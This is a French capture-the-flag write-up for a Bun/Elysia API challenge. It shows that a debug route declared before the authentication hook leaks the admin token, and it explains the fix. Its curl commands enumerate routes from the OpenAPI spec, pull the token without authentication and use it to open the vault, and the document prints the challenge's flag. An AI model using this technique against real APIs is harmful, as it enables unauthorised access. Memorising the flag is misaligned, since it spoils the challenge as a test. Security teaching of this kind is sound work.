# Robinet ouvert

> Le stagiaire du crew Stay Hydrated a codé une API pour la compta de Kevin. Il jure que toutes les routes sont protégées par jeton, la doc le dit.
>
> Ouvrez le coffre de Kevin.

Une API [Elysia](https://elysiajs.com) (Bun) dont la documentation OpenAPI est restée en ligne. Toutes les routes y sont marquées comme protégées, mais une route de debug a été déclarée avant le hook d'authentification, et Elysia n'applique un hook qu'aux routes déclarées après lui.

## Résolution

### 1. La documentation

La racine redirige vers `/openapi`, la documentation interactive (Scalar) générée par le plugin `@elysiajs/openapi`. La spécification brute est sur `/openapi/json` :

```console
$ curl -s http://<instance>/openapi/json | jq -r '.paths | to_entries[] | "\(.key) \(.value | keys | join(","))"'
/api/health get
/api/debug/config get
/api/victimes get
/api/paiements get,post
/api/coffre get
```

Toutes les routes sauf `/api/health` affichent un cadenas (`security: bearer`). La description de `/api/debug/config` est « Route interne. Protéger comme les autres, tkt. »

### 2. Tester les routes sans jeton

La doc déclare la sécurité, mais c'est le code qui l'applique. On teste chaque route sans en-tête `Authorization` :

```console
$ curl -s http://<instance>/api/coffre
{"erreur":"jeton invalide. buvé de l'eau."}
$ curl -s http://<instance>/api/debug/config
{"env":"production","version":"0.4.2-stagiaire","admin_token":"5640f9f1-…","note":"pense a enlevé cette route avant la prod"}
```

La route de debug répond sans jeton et donne le jeton admin.

### 3. Ouvrir le coffre

```console
$ curl -s -H "Authorization: Bearer 5640f9f1-…" http://<instance>/api/coffre
{"contenu":"IUTCTF{l4_d0c_d1t_pr0t3g33_l3_c0d3_d1t_n0n}"}
```

Le jeton est tiré au hasard à chaque démarrage de l'instance : il faut passer par la route de debug. Script complet : [`solve/solve.sh`](solve/solve.sh).

## Pourquoi la route n'est pas protégée

Dans Elysia, les hooks de cycle de vie (`onBeforeHandle`, `derive`, …) ne s'appliquent qu'aux routes enregistrées **après** eux dans la chaîne :

```ts
const api = new Elysia({ prefix: "/api" })
  .get("/health", ...)
  // TODO stagiaire : route de debug, je la mets là vite fait pour tester
  .get("/debug/config", ...)          // déclarée AVANT le hook : pas d'authentification
  .use(bearer())
  .onBeforeHandle(({ bearer, status }) => {
    if (bearer !== ADMIN_TOKEN) return status(401, ...);
  })
  .get("/victimes", ...)              // déclarées après : protégées
  .get("/coffre", ...)
```

Le `security: [{ bearer: [] }]` dans `detail` n'est que de la documentation : il ajoute le cadenas dans l'interface OpenAPI mais ne vérifie rien.

**Correction :** déclarer le hook avant toutes les routes à protéger (ou les regrouper dans un `.guard({ beforeHandle })`), supprimer la route de debug, et ne pas exposer `/openapi` en production.

## Flag

`IUTCTF{l4_d0c_d1t_pr0t3g33_l3_c0d3_d1t_n0n}`
